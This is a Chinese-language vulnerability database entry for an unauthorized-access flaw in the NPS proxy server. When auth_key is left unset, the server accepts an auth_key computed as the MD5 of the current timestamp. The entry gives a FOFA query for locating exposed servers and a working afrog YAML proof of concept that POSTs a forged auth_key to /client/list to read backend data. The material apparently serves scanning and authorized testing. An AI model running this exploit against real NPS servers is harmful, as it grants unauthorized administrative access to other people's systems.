---
title: 'nps-auth-key-unauthorized-access: NPS auth_key 未授权访问漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: NPS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nps-auth-key-unauthorized-access.yaml
biupoc_url: https://poc.biu.life/ti/CQqFgnfqw69g70jkvZ3KNQdBJpCBrvmE3466ZXJiLZT-KjrezCTWWg37wUtU2Ytwe21G8OqkTeGsk9tg0cKmhBrOHnv-112Jbg7ZvuSDl60AaFwDzaoWYA
references:
- https://www.cnblogs.com/yjiejie/p/19537347
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/NPS%20auth_key%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_33331244/article/details/132053299
- https://bbs.chaitin.cn/topic/409
- http://buaq.net/go-167161.html
- https://misakikata.github.io/2022/08/NPS%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE/
- https://chegva.com/6068.html
- https://github.com/Phuong39/nps-auth-bypass
- https://github.com/ehang-io/nps/issues/1090
- https://github.com/yinsel/nps_auth_key_bypass
- https://github.com/foyaga/NPSPOC
- https://cn-sec.com/archives/2166274.html
- https://jishu.zhongguohongke.com/forum.php?mod=viewthread&tid=15
---

# nps-auth-key-unauthorized-access: NPS auth_key 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CQqFgnfqw69g70jkvZ3KNQdBJpCBrvmE3466ZXJiLZT-KjrezCTWWg37wUtU2Ytwe21G8OqkTeGsk9tg0cKmhBrOHnv-112Jbg7ZvuSDl60AaFwDzaoWYA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NPS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NPS auth_key 存在未授权访问漏洞，当 nps.conf 中的 auth_key 未配置时攻击者通过生成特定的请求包可以获取服务器后台权限fofa: body="serializeArray()" && body="/login/verify"

## PoC

```yaml
id: nps-auth-key-unauthorized-access

info:
  name: NPS auth_key 未授权访问漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    NPS auth_key 存在未授权访问漏洞，当 nps.conf 中的 auth_key 未配置时攻击者通过生成特定的请求包可以获取服务器后台权限
    fofa: body="serializeArray()" && body="/login/verify"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/NPS%20auth_key%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
  tags: nps,unauth,fileread
  created: 2023/09/05

set:
  tstamp: timestamp_second(0)
  auth_key: md5(tstamp)
rules:
  r0:
    request:
      method: POST
      path: /client/list
      body: |
        search=&order=asc&offset=0&limit=10&auth_key={{auth_key}}&timestamp={{tstamp}}
    expression: response.status == 200 && response.body.bcontains(b'"bridgePort":') && response.body.bcontains(b'"bridgeType":')
expression: r0()
```

独立文件：[`pocs/2025/2025_nps-auth-key-unauthorized-access-nps-auth-key-未授权访问漏洞.yaml`](../../pocs/2025/2025_nps-auth-key-unauthorized-access-nps-auth-key-未授权访问漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nps-auth-key-unauthorized-access.yaml
- https://www.cnblogs.com/yjiejie/p/19537347
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/NPS%20auth_key%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_33331244/article/details/132053299
- https://bbs.chaitin.cn/topic/409
- http://buaq.net/go-167161.html
- https://misakikata.github.io/2022/08/NPS%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE/
- https://chegva.com/6068.html
- https://github.com/Phuong39/nps-auth-bypass
- https://github.com/ehang-io/nps/issues/1090
- https://github.com/yinsel/nps_auth_key_bypass
- https://github.com/foyaga/NPSPOC
- https://cn-sec.com/archives/2166274.html
- https://jishu.zhongguohongke.com/forum.php?mod=viewthread&tid=15
